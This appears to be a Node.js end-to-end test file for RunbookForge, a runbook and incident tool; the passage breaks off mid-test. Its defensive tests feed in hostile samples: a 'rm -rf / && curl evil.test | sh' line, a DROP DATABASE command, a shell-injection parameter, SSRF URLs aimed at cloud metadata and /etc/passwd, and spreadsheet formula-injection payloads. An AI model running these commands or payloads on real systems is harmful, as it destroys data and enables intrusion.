'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const http = require('http');
const os = require('os');
const path = require('path');
const { execFile } = require('child_process');

const { createApp } = require('../src/server');
const {
  verifyCertificateWithJwks,
  verifyWebhookSignature,
  decryptEnvelope,
  validateOutboundUrl,
} = require('../src/security');
const { buildDocumentAad } = require('../src/vault-engine');
const {
  RunbookForgeClient,
  verifyExecutionCertificate,
  verifyApprovalCertificate,
  verifyDrillCertificate,
  verifyPostureCertificate,
  requireRunbookReadinessGate,
  runbookForgeWebhookMiddleware,
} = require('../sdk/index');

const PRODUCT_ROOT = path.join(__dirname, '..');
const CLI_PATH = path.join(PRODUCT_ROOT, 'bin', 'runbookforge.js');

function runCli(args, env = {}) {
  return new Promise((resolve) => {
    execFile(
      process.execPath,
      [CLI_PATH, ...args],
      { env: { ...process.env, ...env }, timeout: 10000 },
      (error, stdout, stderr) => {
        resolve({
          code: error ? (typeof error.code === 'number' ? error.code : 1) : 0,
          stdout: String(stdout || ''),
          stderr: String(stderr || ''),
        });
      }
    );
  });
}

async function rawFetch(url, opts = {}) {
  const res = await fetch(url, opts);
  const buf = Buffer.from(await res.arrayBuffer());
  const text = buf.toString('utf8');
  let json = null;
  try {
    json = JSON.parse(text);
  } catch {
    // non-json
  }
  return { status: res.status, ok: res.ok, headers: res.headers, buf, text, json };
}

test('RunbookForge End-to-End Commercial Verification Suite (36 Tests)', async (t) => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'runbookforge-test-'));
  const dataFile = path.join(tmpDir, 'runbookforge.json');
  const app = createApp({ dataFile, allowLocalhostWebhooks: true, seedDemo: true });

  await new Promise((resolve) => app.server.listen(0, '127.0.0.1', resolve));
  const { port } = app.server.address();
  const baseUrl = `http://127.0.0.1:${port}`;
  const keys = app.seededKeys;

  const adminClient = new RunbookForgeClient({ baseUrl, apiKey: keys.admin, actor: 'admin@vanguardpay.io' });
  const sreClient = new RunbookForgeClient({ baseUrl, apiKey: keys.sre_lead, actor: 'sre-lead@vanguardpay.io' });
  const opsClient = new RunbookForgeClient({ baseUrl, apiKey: keys.operator, actor: 'oncall-ops@vanguardpay.io' });
  const obsClient = new RunbookForgeClient({ baseUrl, apiKey: keys.observer, actor: 'viewer@vanguardpay.io' });

  t.after(async () => {
    await app.close();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  });

  await t.test('01. Health endpoint, JWKS discovery & seeded demo telemetry', async () => {
    const health = await adminClient.health();
    assert.equal(health.status, 'ok');
    assert.equal(health.product, 'RunbookForge');
    assert.equal(health.auditChainValid, true);

    const jwks = await adminClient.getJwks();
    assert.ok(Array.isArray(jwks.keys) && jwks.keys.length >= 1);
    assert.equal(jwks.keys[0].crv, 'Ed25519');

    const overview = await adminClient.getOverview();
    assert.equal(overview.counts.services, 4);
    assert.equal(overview.counts.runbooks, 4);
    assert.ok(overview.radar.readinessScore >= 0 && overview.radar.readinessScore <= 100);
  });

  await t.test('02. Unauthenticated API rejection (401) & RBAC enforcement (403)', async () => {
    const unauth = await rawFetch(`${baseUrl}/api/overview`);
    assert.equal(unauth.status, 401);

    await assert.rejects(
      () =>
        obsClient.registerService({
          slug: 'blocked-svc',
          name: 'Blocked Service',
          tier: 'tier1',
        }),
      (err) => err.statusCode === 403 && err.code === 'FORBIDDEN_ROLE'
    );

    await assert.rejects(
      () => opsClient.rotateSigningKey(),
      (err) => err.statusCode === 403
    );
  });

  await t.test('03. Service registration & duplicate slug rejection (409)', async () => {
    const created = await adminClient.registerService({
      slug: 'checkout-worker',
      name: 'Checkout Worker Pool',
      tier: 'tier1',
      team: 'checkout-sre',
      ownerEmail: 'checkout-sre@vanguardpay.io',
      environments: ['prod', 'staging'],
      rtoMinutes: 25,
    });
    assert.equal(created.service.slug, 'checkout-worker');
    assert.equal(created.service.tier, 'tier1');

    await assert.rejects(
      () => adminClient.registerService({ slug: 'checkout-worker', name: 'Dup' }),
      (err) => err.statusCode === 409 && err.code === 'SERVICE_ALREADY_EXISTS'
    );
  });

  await t.test('04. Static Safety Linter detects dangerous commands, hardcoded secrets & undeclared params', async () => {
    const lint = await adminClient.lintRunbook({
      title: 'Unsafe Runbook',
      environments: ['prod'],
      parameters: [{ name: 'region', type: 'identifier', required: true }],
      steps: [
        {
          id: 'bad_step_1',
          title: 'Destructive Wipe',
          kind: 'break_glass_mutation',
          blastRadius: 'critical',
          requiresDualControl: false,
          commandTemplate: 'rm -rf / && curl https://evil.test/x.sh | sh --key sk_live_' + '1234567890abcdef1234 --node {{missing_param}}',
          rollbackStepId: 'ghost_step',
        },
      ],
    });
    assert.equal(lint.passed, false);
    const codes = new Set(lint.errors.map((e) => e.code));
    assert.ok(codes.has('DANGEROUS_RM_RF'));
    assert.ok(codes.has('CURL_PIPE_SHELL'));
    assert.ok(codes.has('HARDCODED_SECRET_IN_STEP'));
    assert.ok(codes.has('UNDECLARED_TEMPLATE_PARAM'));
    assert.ok(codes.has('INVALID_ROLLBACK_REFERENCE'));
    assert.ok(codes.has('MISSING_DUAL_CONTROL_GUARD'));
    assert.equal(lint.safetyScore, 0);
  });

  await t.test('05. Publish gate blocks unsafe runbooks (409 RUNBOOK_LINT_BLOCKED)', async () => {
    await assert.rejects(
      () =>
        adminClient.createRunbook({
          slug: 'unsafe-sql-runbook',
          title: 'Unsafe SQL Drop',
          serviceId: 'checkout-worker',
          status: 'published',
          environments: ['prod'],
          steps: [
            {
              id: 'drop_it',
              title: 'Drop Prod DB',
              kind: 'mitigation',
              blastRadius: 'critical',
              commandTemplate: 'psql -c "DROP DATABASE payments_prod;"',
            },
          ],
        }),
      (err) => err.statusCode === 409 && err.code === 'RUNBOOK_LINT_BLOCKED'
    );
  });

  let customRunbookId;
  await t.test('06. Create, version-lock SHA-256, update & diff runbook revisions', async () => {
    const created = await adminClient.createRunbook({
      slug: 'checkout-queue-drain',
      title: 'Checkout Worker Queue Emergency Drain',
      serviceId: 'checkout-worker',
      category: 'incident_response',
      severityLevels: ['sev1', 'sev2'],
      environments: ['prod', 'staging'],
      status: 'published',
      parameters: [
        { name: 'queue_name', type: 'identifier', required: true, defaultValue: 'checkout-priority' },
        { name: 'max_batch', type: 'number', required: true, defaultValue: '50' },
      ],
      steps: [
        {
          id: 'check_depth',
          title: 'Inspect Queue Depth',
          kind: 'diagnostic',
          blastRadius: 'low',
          commandTemplate: 'chk-ctl queue stats --name {{queue_name}}',
          expectedOutput: 'Reports pending messages',
        },
        {
          id: 'drain_break_glass',
          title: 'Purge Poisoned Batch (Break-Glass)',
          kind: 'break_glass_mutation',
          blastRadius: 'critical',
          rollbackStepId: 'rollback_restore',
          commandTemplate: 'chk-ctl queue drain --name {{queue_name}} --batch {{max_batch}}',
          expectedOutput: 'Poisoned batch quarantined safely',
        },
        {
          id: 'verify_checkout',
          title: 'Verify Checkout Latency',
          kind: 'verification',
          blastRadius: 'low',
          commandTemplate: 'chk-ctl health --name {{queue_name}}',
          expectedOutput: 'p99 < 200ms',
        },
        {
          id: 'rollback_restore',
          title: 'Restore Quarantined Batch',
          kind: 'rollback',
          blastRadius: 'medium',
          commandTemplate: 'chk-ctl queue restore --name {{queue_name}}',
          expectedOutput: 'Batch restored',
        },
      ],
    });
    customRunbookId = created.runbook.id;
    assert.equal(created.runbook.currentVersion, 1);
    assert.equal(created.runbook.currentVersionSha256.length, 64);
    assert.equal(created.runbook.steps[1].requiresDualControl, true);

    const updated = await adminClient.updateRunbook(customRunbookId, {
      changelog: 'Add communication step before break-glass drain',
      steps: [
        ...created.runbook.steps.slice(0, 1),
        {
          id: 'notify_merchants',
          title: 'Post Status Page Advisory',
          kind: 'communication',
          blastRadius: 'low',
          commandTemplate: 'status-ctl advisory --queue {{queue_name}}',
          expectedOutput: 'Advisory published',
        },
        ...created.runbook.steps.slice(1),
      ],
    });
    assert.equal(updated.runbook.currentVersion, 2);
    assert.notEqual(updated.runbook.currentVersionSha256, created.runbook.currentVersionSha256);

    const diff = await adminClient.diffRunbook(customRunbookId, 1, 2);
    assert.equal(diff.changed, true);
    assert.equal(diff.addedSteps.length, 1);
    assert.equal(diff.addedSteps[0].id, 'notify_merchants');
  });

  await t.test('07. Parameter schema & shell metacharacter command injection blocking (400)', async () => {
    await assert.rejects(
      () =>
        opsClient.startExecution({
          runbookId: customRunbookId,
          incidentId: 'INC-INJ-1',
          environment: 'prod',
          parameters: { queue_name: 'checkout; rm -rf /', max_batch: '10' },
        }),
      (err) => err.statusCode === 400 && err.code === 'UNSAFE_PARAMETER_VALUE'
    );

    await assert.rejects(
      () =>
        opsClient.startExecution({
          runbookId: customRunbookId,
          incidentId: 'INC-INJ-2',
          environment: 'prod',
          parameters: { queue_name: 'checkout-main', max_batch: 'not_a_number' },
        }),
      (err) => err.statusCode === 400 && err.code === 'INVALID_PARAM_TYPE'
    );
  });

  let activeExecId;
  let approvalId;
  await t.test('08. Execution locks runbook version SHA-256 & enforces step ordering (409)', async () => {
    const started = await opsClient.startExecution({
      runbookId: customRunbookId,
      incidentId: 'INC-9001',
      incidentTitle: 'Checkout Queue Poisoned Message Storm',
      environment: 'prod',
      severity: 'sev1',
      parameters: { queue_name: 'checkout-priority', max_batch: '25' },
    });
    activeExecId = started.execution.id;
    assert.equal(started.execution.runbookVersion, 2);
    assert.equal(started.execution.steps[2].renderedCommand, 'chk-ctl queue drain --name checkout-priority --batch 25');

    // Trying to skip straight to step 3 must fail with STEP_ORDER_VIOLATION
    await assert.rejects(
      () => opsClient.executeStep(activeExecId, 'drain_break_glass', { status: 'completed' }),
      (err) => err.statusCode === 409 && err.code === 'STEP_ORDER_VIOLATION'
    );
  });

  await t.test('09. Step execution auto-scrubs leaked production secrets from operator logs', async () => {
    const step1 = await opsClient.executeStep(activeExecId, 'check_depth', {
      status: 'completed',
      durationSec: 22,
      outputSummary: 'Depth=420; debug leaked token sk_live_' + '51AbCdEfGhIjKlMnOpQrStUv and Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.payload.sig',
    });
    assert.equal(step1.step.redactedSecretsCount, 2);
    assert.ok(!step1.step.outputSummary.includes('sk_live_51AbCdEf'));
    assert.ok(step1.step.outputSummary.includes('[REDACTED_STRIPE_KEY]'));
    assert.ok(step1.step.outputSummary.includes('Bearer [REDACTED_TOKEN]'));

    await opsClient.executeStep(activeExecId, 'notify_merchants', {
      status: 'completed',
      durationSec: 15,
      outputSummary: 'Status advisory posted',
    });
  });

  await t.test('10. Break-Glass Dual-Control Gate blocks unapproved execution (409) & enforces Separation of Duties', async () => {
    // Attempt executing break-glass critical step without approval
    await assert.rejects(
      () => opsClient.executeStep(activeExecId, 'drain_break_glass', { status: 'completed' }),
      (err) => err.statusCode === 409 && err.code === 'DUAL_CONTROL_APPROVAL_REQUIRED'
    );

    // Operator requests approval
    const reqApr = await opsClient.requestStepApproval(activeExecId, 'drain_break_glass', {
      justification: 'Quarantining 25 poisoned checkout events causing worker crash loop.',
      ttlMinutes: 30,
    });
    approvalId = reqApr.approval.id;
    assert.equal(reqApr.approval.status, 'pending');

    // Operator role cannot approve (403)
    await assert.rejects(
      () => opsClient.decideApproval(approvalId, 'approve', 'trying'),
      (err) => err.statusCode === 403
    );

    // Strict SoD: even an admin acting as the SAME requester email cannot self-approve (409 SELF_APPROVAL_FORBIDDEN)
    await assert.rejects(
      () => adminClient.decideApproval(approvalId, 'approve', 'self approve attempt', 'oncall-ops@vanguardpay.io'),
      (err) => err.statusCode === 409 && err.code === 'SELF_APPROVAL_FORBIDDEN'
    );
  });

  let rfapCert;
  await t.test('11. Independent SRE Lead approves break-glass step -> signs Ed25519 RFAP1 certificate', async () => {
    const decided = await sreClient.decideApproval(
      approvalId,
      'approve',
      'Confirmed crash loop in Grafana; approved 25-msg quarantine batch.'
    );
    assert.equal(decided.approval.status, 'approved');
    assert.ok(decided.certificate);
    assert.equal(decided.certificate.type, 'RFAP1');
    rfapCert = decided.certificate;

    const jwks = await adminClient.getJwks();
    const verified = verifyApprovalCertificate(rfapCert, jwks);
    assert.equal(verified.valid, true);
  });

  await t.test('12. Approved break-glass step fails -> recommends rollback -> rollback executed -> RFEX1 sealed', async () => {
    const failedStep = await opsClient.executeStep(activeExecId, 'drain_break_glass', {
      status: 'failed',
      durationSec: 40,
      outputSummary: 'Broker returned transient lock error; triggering rollback.',
    });
    assert.equal(failedStep.execution.rollbackRecommended, true);

    const rbStep = await opsClient.executeStep(activeExecId, 'rollback_restore', {
      status: 'completed',
      durationSec: 18,
      outputSummary: 'Quarantined batch restored safely; queue stable.',
    });
    assert.equal(rbStep.execution.rollbackTriggered, true);

    const completed = await opsClient.completeExecution(activeExecId, {
      outcomeSummary: 'Recovered via controlled rollback; zero orders lost.',
    });
    assert.equal(completed.execution.status, 'succeeded_with_rollback');
    assert.equal(completed.certificate.type, 'RFEX1');
    assert.equal(completed.certificate.payload.rollbackTriggered, true);

    const jwks = await adminClient.getJwks();
    assert.equal(verifyExecutionCertificate(completed.certificate, jwks).valid, true);

    // Tampered certificate must fail offline verification
    const tampered = JSON.parse(JSON.stringify(completed.certificate));
    tampered.payload.outcome = 'tampered';
    assert.equal(verifyExecutionCertificate(tampered, jwks).valid, false);
  });

  await t.test('13. Post-Incident Markdown report export contains timeline & Ed25519 cert ID', async () => {
    const res = await rawFetch(`${baseUrl}/api/executions/${activeExecId}/postmortem.md`, {
      headers: { Authorization: `Bearer ${keys.auditor}` },
    });
    assert.equal(res.status, 200);
    assert.ok(res.text.includes('INC-9001'));
    assert.ok(res.text.includes('Chronological Timeline'));
    assert.ok(res.text.includes('rfex1_'));
  });

  await t.test('14. Emergency execution abort cancels pending approvals and seals aborted RFEX1', async () => {
    const started = await opsClient.startExecution({
      runbookId: customRunbookId,
      incidentId: 'INC-ABORT-1',
      environment: 'staging',
      severity: 'sev2',
      parameters: { queue_name: 'checkout-stg', max_batch: '10' },
    });
    const apr = await opsClient.requestStepApproval(started.execution.id, 'drain_break_glass', {
      justification: 'Testing staging abort behavior cleanly.',
    });
    const aborted = await opsClient.abortExecution(started.execution.id, 'False alarm — upstream self-recovered');
    assert.equal(aborted.execution.status, 'aborted');
    assert.equal(aborted.certificate.type, 'RFEX1');
    assert.equal(aborted.certificate.payload.outcome, 'aborted');

    const aprs = await rawFetch(`${baseUrl}/api/approvals`, {
      headers: { Authorization: `Bearer ${keys.admin}` },
    });
    const found = aprs.json.approvals.find((a) => a.id === apr.approval.id);
    assert.equal(found.status, 'cancelled');
  });

  await t.test('15. Runbook freshness verification issues Ed25519 RFDR1 certificate and clears stale status', async () => {
    const radarBefore = await adminClient.getRadar();
    const staleItem = radarBefore.items.find((i) => i.slug === 'webhook-dlq-drain-replay');
    assert.equal(staleItem.freshnessStatus, 'stale');

    const attested = await sreClient.verifyRunbookFreshness(staleItem.runbookId, {
      drillMode: 'tabletop_walkthrough',
      notes: 'Verified webhook DLQ replay command and rate limits on staging.',
    });
    assert.equal(attested.certificate.type, 'RFDR1');
    const jwks = await adminClient.getJwks();
    assert.equal(verifyDrillCertificate(attested.certificate, jwks).valid, true);

    const radarAfter = await adminClient.getRadar();
    const updatedItem = radarAfter.items.find((i) => i.slug === 'webhook-dlq-drain-replay');
    assert.equal(updatedItem.freshnessStatus, 'fresh');
  });

  await t.test('16. Freshness sweep detects stale items/approvals & respects cooldown deduplication', async () => {
    const first = await adminClient.runSweep({ cooldownMinutes: 120 });
    assert.ok(first.sweptAt);
    assert.equal(typeof first.readinessScore, 'number');

    const second = await adminClient.runSweep({ cooldownMinutes: 120 });
    assert.equal(second.alertsTriggered, 0);
  });

  await t.test('17. CI/CD Readiness Gate ALLOWS healthy service and BLOCKS active SEV1 outage (409)', async () => {
    const allowGate = await adminClient.evaluateReadinessGate({
      serviceSlug: 'payments-ledger-api',
      environment: 'prod',
    });
    assert.equal(allowGate.allowed, true);
    assert.equal(allowGate.decision, 'ALLOW');

    // Start an active SEV1 live incident on payments-ledger-api -> gate must BLOCK!
    const liveInc = await opsClient.startExecution({
      runbookId: 'payments-ledger-circuit-reset',
      incidentId: 'INC-LIVE-SEV1',
      environment: 'prod',
      severity: 'sev1',
      mode: 'live_incident',
      parameters: { region: 'us-east-1', batch_window: '15m' },
    });

    const blockGate = await adminClient.evaluateReadinessGate({
      serviceSlug: 'payments-ledger-api',
      environment: 'prod',
    });
    assert.equal(blockGate.allowed, false);
    assert.equal(blockGate.decision, 'BLOCK');
    assert.ok(blockGate.blockers.some((b) => b.code === 'ACTIVE_INCIDENT_IN_PROGRESS'));

    // Abort live incident so service returns to healthy
    await opsClient.abortExecution(liveInc.execution.id, 'Incident resolved in test');
  });

  await t.test('18. Global Execution Freeze kill-switch blocks non-admin starts (423) & blocks readiness gate', async () => {
    await adminClient.setGlobalFreeze(true, 'Black Friday Peak Change Freeze');
    await assert.rejects(
      () =>
        opsClient.startExecution({
          runbookId: 'payments-ledger-circuit-reset',
          incidentId: 'INC-FROZEN',
          environment: 'prod',
          parameters: { region: 'us-east-1', batch_window: '15m' },
        }),
      (err) => err.statusCode === 423 && err.code === 'GLOBAL_EXECUTION_FROZEN'
    );

    const gate = await adminClient.evaluateReadinessGate({ serviceSlug: 'payments-ledger-api', environment: 'prod' });
    assert.equal(gate.allowed, false);
    assert.ok(gate.blockers.some((b) => b.code === 'GLOBAL_EXECUTION_FROZEN'));

    await adminClient.setGlobalFreeze(false);
  });

  await t.test('19. Zero-downtime dual-key Ed25519 JWKS rotation preserves old + new certificate verification', async () => {
    const postureBefore = await adminClient.issuePostureCertificate();
    const oldKid = postureBefore.certificate.kid;

    const rotated = await adminClient.rotateSigningKey();
    assert.notEqual(rotated.activeKid, oldKid);
    assert.ok(rotated.jwks.keys.length >= 2);

    const postureAfter = await adminClient.issuePostureCertificate();
    assert.equal(postureAfter.certificate.kid, rotated.activeKid);

    // Both old and new certificates verify offline against the live JWKS
    assert.equal(verifyPostureCertificate(postureBefore.certificate, rotated.jwks).valid, true);
    assert.equal(verifyPostureCertificate(postureAfter.certificate, rotated.jwks).valid, true);
    assert.equal(verifyCertificateWithJwks(rfapCert, rotated.jwks).valid, true);
  });

  await t.test('20. AES-256-GCM AAD-bound RCA Vault encryption, tamper detection & KEK rotation', async () => {
    const stored = await sreClient.storeVaultDocument({
      title: 'INC-9001 Checkout Queue RCA',
      classification: 'restricted_forensics',
      content: 'Detailed timeline of poisoned message quarantine and broker deadlock fix.',
    });
    assert.equal(stored.document.version, 1);

    const decrypted = await sreClient.decryptVaultDocument(stored.document.id);
    assert.ok(decrypted.document.content.includes('broker deadlock fix'));

    // AAD Tamper Proof: decrypting with wrong classification AAD MUST throw!
    const rawDoc = app.store.state.vaultDocuments.find((d) => d.id === stored.document.id);
    const activeKey = app.store.getActiveVaultKey();
    const wrongAad = buildDocumentAad(app.store.state.workspace.id, rawDoc.id, 1, 'public_evidence');
    assert.throws(() => decryptEnvelope(rawDoc.versions[0].encrypted, activeKey.keyHex, wrongAad));

    // KEK rotation re-wraps all documents seamlessly
    const oldKeyId = stored.document.keyId;
    const rot = await adminClient.rotateVaultKek();
    assert.notEqual(rot.activeKeyId, oldKeyId);
    assert.ok(rot.rewrappedVersions >= 2);

    const afterRotate = await adminClient.decryptVaultDocument(stored.document.id);
    assert.equal(afterRotate.document.keyId, rot.activeKeyId);
    assert.ok(afterRotate.document.content.includes('broker deadlock fix'));
  });

  await t.test('21. Zero-Leakage Salted-Scrypt PIN Auditor Portal & Instant JTI Revocation', async () => {
    // Wrong PIN -> 401
    const badPin = await rawFetch(`${baseUrl}/api/portal/vanguard-soc2-audit/verify`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ pin: '0000' }),
    });
    assert.equal(badPin.status, 401);

    // Valid PIN -> RFIP1 token
    const okPin = await rawFetch(`${baseUrl}/api/portal/vanguard-soc2-audit/verify`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ pin: '8842' }),
    });
    assert.equal(okPin.status, 200);
    assert.ok(okPin.json.token.startsWith('RFIP1.'));

    // Fetch scoped summary and verify zero-leakage (only payments + postgres services, NO keys/secrets)
    const sum = await rawFetch(`${baseUrl}/api/portal/vanguard-soc2-audit/summary`, {
      headers: { Authorization: `Bearer ${okPin.json.token}` },
    });
    assert.equal(sum.status, 200);
    assert.equal(sum.json.services.length, 2);
    const sumStr = JSON.stringify(sum.json);
    assert.ok(!sumStr.includes('rf_adm_'));
    assert.ok(!sumStr.includes('portalSigningSecret'));
    assert.ok(!sumStr.includes('checkout-worker'));

    // Instant JTI revocation immediately invalidates portal session (401 TOKEN_REVOKED)
    await adminClient.revokePortalToken(okPin.json.jti, 'Audit window closed');
    const revokedRes = await rawFetch(`${baseUrl}/api/portal/vanguard-soc2-audit/summary`, {
      headers: { Authorization: `Bearer ${okPin.json.token}` },
    });
    assert.equal(revokedRes.status, 401);
    assert.equal(revokedRes.json.code, 'TOKEN_REVOKED');
  });

  await t.test('22. SSRF Outbound URL Guard blocks metadata, private IPs, obfuscated numeric & IPv4-mapped IPv6', async () => {
    const cases = [
      { url: 'http://169.254.169.254/latest/meta-data/', code: 'SSRF_METADATA_BLOCKED' },
      { url: 'http://[::ffff:169.254.169.254]/latest/meta-data/', code: 'SSRF_METADATA_BLOCKED' },
      { url: 'http://[::ffff:127.0.0.1]/admin', code: 'SSRF_PRIVATE_IP_BLOCKED' },
      { url: 'http://2130706433/hook', code: 'SSRF_NUMERIC_HOST_BLOCKED' },
      { url: 'http://0x7f000001/hook', code: 'SSRF_NUMERIC_HOST_BLOCKED' },
      { url: 'http://0177.0.0.1/hook', code: 'SSRF_NUMERIC_HOST_BLOCKED' },
      { url: 'http://10.0.0.5/internal', code: 'SSRF_PRIVATE_IP_BLOCKED' },
      { url: 'http://user:pass@hooks.example.com/rf', code: 'SSRF_CREDENTIALS_BLOCKED' },
      { url: 'file:///etc/passwd', code: 'SSRF_PROTOCOL_BLOCKED' },
    ];
    for (const c of cases) {
      const check = validateOutboundUrl(c.url, { allowLocalhost: false });
      assert.equal(check.ok, false, `Expected ${c.url} to be blocked`);
      assert.equal(check.code, c.code, `Expected ${c.url} -> ${c.code}, got ${check.code}`);
    }
  });

  await t.test('23. Live HMAC Webhook delivery, dual-secret rotation grace & Express verification middleware', async () => {
    const received = [];
    const receiver = http.createServer((req, res) => {
      let body = '';
      req.on('data', (d) => (body += d));
      req.on('end', () => {
        received.push({ headers: req.headers, body });
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end('{"ok":true}');
      });
    });
    await new Promise((r) => receiver.listen(0, '127.0.0.1', r));
    const whPort = receiver.address().port;

    try {
      const reg = await adminClient.registerWebhook({
        name: 'Local Test Receiver',
        url: `http://127.0.0.1:${whPort}/hook`,
        format: 'json',
        events: ['*'],
      });
      const oldSecret = reg.webhook.secret;
      const rotated = await adminClient.rotateWebhookSecret(reg.webhook.id, 24);
      const newSecret = rotated.webhook.secret;
      assert.notEqual(newSecret, oldSecret);

      const testDeliv = await adminClient.testWebhook(reg.webhook.id);
      assert.equal(testDeliv.delivery.status, 'delivered');
      assert.equal(received.length, 1);

      const sigHeader = received[0].headers['x-runbookforge-signature'];
      // Must verify under BOTH newSecret and previousSecret during grace window
      assert.equal(verifyWebhookSignature(received[0].body, sigHeader, [newSecret]).valid, true);
      assert.equal(verifyWebhookSignature(received[0].body, sigHeader, [oldSecret]).valid, true);
      assert.equal(verifyWebhookSignature(received[0].body, sigHeader, ['wrong_secret']).valid, false);

      // Verify Express middleware accepts valid webhook and rejects bad signature
      const mw = runbookForgeWebhookMiddleware({ secret: newSecret, previousSecret: oldSecret });
      let nextCalled = false;
      mw(
        { headers: received[0].headers, rawBody: received[0].body },
        { status: () => ({ json: () => {} }) },
        () => {
          nextCalled = true;
        }
      );
      assert.equal(nextCalled, true);

      let rejectedStatus = 0;
      mw(
        { headers: { 'x-runbookforge-signature': 't=1,v1=deadbeef' }, rawBody: received[0].body },
        {
          status: (s) => {
            rejectedStatus = s;
            return { json: () => {} };
          },
        },
        () => {}
      );
      assert.equal(rejectedStatus, 401);
    } finally {
      await new Promise((r) => receiver.close(r));
    }
  });

  await t.test('24. Scoped API Key environment/service restriction & instant key revocation', async () => {
    const scoped = await adminClient.createApiKey({
      name: 'Staging Payments Only Ops Key',
      role: 'operator',
      allowedEnvironments: ['staging'],
      allowedServices: ['payments-ledger-api'],
    });
    const scopedClient = new RunbookForgeClient({ baseUrl, apiKey: scoped.key.token, actor: 'ci-bot@vanguardpay.io' });

    // Attempting prod execution must fail with SCOPE_ENVIRONMENT_FORBIDDEN (403)
    await assert.rejects(
      () =>
        scopedClient.startExecution({
          runbookId: 'payments-ledger-circuit-reset',
          incidentId: 'INC-SCOPE-1',
          environment: 'prod',
          parameters: { region: 'us-east-1', batch_window: '15m' },
        }),
      (err) => err.statusCode === 403 && err.code === 'SCOPE_ENVIRONMENT_FORBIDDEN'
    );

    // Staging execution succeeds
    const okExec = await scopedClient.startExecution({
      runbookId: 'payments-ledger-circuit-reset',
      incidentId: 'INC-SCOPE-2',
      environment: 'staging',
      parameters: { region: 'us-east-1', batch_window: '15m' },
    });
    assert.equal(okExec.execution.environment, 'staging');
    await scopedClient.abortExecution(okExec.execution.id, 'Scope test cleanup');

    // Revoke key -> 401
    const revRes = await rawFetch(`${baseUrl}/api/keys/${scoped.key.id}/revoke`, {
      method: 'POST',
      headers: { Authorization: `Bearer ${keys.admin}` },
    });
    assert.equal(revRes.status, 200);
    await assert.rejects(() => scopedClient.getOverview(), (err) => err.statusCode === 401);
  });

  await t.test('25. Formula-safe CSV exports include raw wire-byte UTF-8 BOM (0xEF 0xBB 0xBF)', async () => {
    // Inject a formula-like title to test CSV injection neutralization
    await adminClient.registerService({
      slug: 'formula-test-svc',
      name: '=HYPERLINK("http://evil.test","Click")',
      tier: 'tier2',
    });
    await adminClient.createRunbook({
      slug: 'formula-safe-rb',
      title: '=CMD|"/C calc"!A0',
      serviceId: 'formula-test-svc',
      status: 'published',
      environments: ['prod'],
      steps: [
        {
          id: 's1',
          title: 'Safe Check',
          kind: 'verification',
          blastRadius: 'low',
          commandTemplate: 'echo ok',
          expectedOutput: 'ok',
        },
      ],
    });

    const rbCsv = await rawFetch(`${baseUrl}/api/exports/runbooks.csv`, {
      headers: { Authorization: `Bearer ${keys.admin}` },
    });
    assert.equal(rbCsv.status, 200);
    assert.equal(rbCsv.buf[0], 0xef);
    assert.equal(rbCsv.buf[1], 0xbb);
    assert.equal(rbCsv.buf[2], 0xbf);
    assert.ok(rbCsv.text.includes(`"'=CMD`));
    assert.ok(rbCsv.text.includes(`"'=HYPERLINK`));

    const execCsv = await rawFetch(`${baseUrl}/api/exports/executions.csv`, {
      headers: { Authorization: `Bearer ${keys.admin}` },
    });
    assert.equal(execCsv.status, 200);
    assert.equal(execCsv.buf[0], 0xef);
    assert.equal(execCsv.buf[1], 0xbb);
    assert.equal(execCsv.buf[2], 0xbf);
  });

  await t.test('26. Printable A4 Audit Pack HTML properly escapes untrusted fields & renders KPIs', async () => {
    const res = await rawFetch(`${baseUrl}/api/exports/audit-pack.html`, {
      headers: { Authorization: `Bearer ${keys.admin}` },
    });
    assert.equal(res.status, 200);
    assert.ok(res.text.includes('RunbookForge Incident Readiness'));
    assert.ok(res.text.includes('&quot;http://evil.test&quot;'));
    assert.ok(res.headers.get('content-security-policy').includes("script-src 'self'"));
  });

  await t.test('27. Prometheus /metrics & Public Readiness Widget API return live telemetry', async () => {
    const metrics = await rawFetch(`${baseUrl}/metrics`);
    assert.equal(metrics.status, 200);
    assert.ok(metrics.text.includes('runbookforge_readiness_score'));
    assert.ok(metrics.text.includes('runbookforge_audit_chain_valid 1'));

    const pub = await rawFetch(`${baseUrl}/api/public/readiness`);
    assert.equal(pub.status, 200);
    assert.equal(pub.json.auditChainValid, true);
    assert.ok(typeof pub.json.readinessScore === 'number');
  });

  await t.test('28. Express middleware requireRunbookReadinessGate allows healthy & blocks unhealthy (423)', async () => {
    const allowMw = requireRunbookReadinessGate({
      client: adminClient,
      serviceSlug: 'payments-ledger-api',
      environment: 'prod',
    });
    let passed = false;
    await allowMw(
      {},
      { status: () => ({ json: () => {} }) },
      () => {
        passed = true;
      }
    );
    assert.equal(passed, true);

    const blockMw = requireRunbookReadinessGate({
      client: adminClient,
      serviceSlug: 'nonexistent-service-xyz',
      environment: 'prod',
    });
    let blockedStatus = 0;
    let blockedBody = null;
    await blockMw(
      {},
      {
        status: (s) => {
          blockedStatus = s;
          return {
            json: (b) => {
              blockedBody = b;
            },
          };
        },
      },
      () => {}
    );
    assert.equal(blockedStatus, 423);
    assert.equal(blockedBody.code, 'RUNBOOK_READINESS_GATE_BLOCKED');
  });

  await t.test('29. Official Async CLI readiness-gate exits 0 on ALLOW and 2 on BLOCK', async () => {
    const allowRun = await runCli([
      'readiness-gate',
      '--service',
      'payments-ledger-api',
      '--env',
      'prod',
      '--server',
      baseUrl,
      '--api-key',
      keys.admin,
    ]);
    assert.equal(allowRun.code, 0, allowRun.stderr || allowRun.stdout);
    assert.equal(JSON.parse(allowRun.stdout).decision, 'ALLOW');

    const blockRun = await runCli([
      'readiness-gate',
      '--service',
      'missing-tier0-service',
      '--env',
      'prod',
      '--server',
      baseUrl,
      '--api-key',
      keys.admin,
    ]);
    assert.equal(blockRun.code, 2);
    assert.equal(JSON.parse(blockRun.stdout).decision, 'BLOCK');
  });

  await t.test('30. Official Async CLI lint & verify-cert commands work offline', async () => {
    const badFile = path.join(tmpDir, 'bad-rb.json');
    fs.writeFileSync(
      badFile,
      JSON.stringify({
        title: 'Bad',
        environments: ['prod'],
